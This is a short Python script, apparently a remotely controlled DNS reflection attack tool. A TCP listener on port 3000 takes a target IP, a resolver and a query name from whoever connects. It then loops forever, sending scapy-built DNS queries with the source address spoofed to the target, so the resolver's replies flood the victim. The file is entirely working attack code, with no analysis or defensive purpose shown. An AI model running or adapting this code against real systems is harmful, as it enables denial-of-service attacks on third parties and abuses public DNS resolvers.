import socket
from scapy.all import *

def start_server(host, port):
    while True:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind((host, port))
        s.listen(1)
        soc, _ = s.accept()
        soc.send("Connection established\n".encode())

        soc.send("Write target IP\n".encode())
        target_IP = soc.recv(1024)
        """if not isIPv4(target_IP):
            soc.send("Invalid IP".encode())
            continue"""



        soc.send("Write destination IP\n".encode())
        resolver = soc.recv(1024)

        soc.send("Write query name\n".encode())
        query = soc.recv(1024)


        execute_attack(target_IP, resolver, query)



def execute_attack(target_IP, resolver, query):
        while True:
            packet = IP(src=target_IP.decode(), dst=resolver.decode()) / \
                     UDP(dport=(53)) / \
                     DNS(qd=DNSQR(qname=query.decode()))

            send(packet, verbose=True)


def isIPv4(ip: bytes) -> bool:
    try:
        socket.inet_aton(ip.decode().strip())
        return True
    except (UnicodeDecodeError, socket.error):
        return False


def main():
    start_server("0.0.0.0", 3000)

main()


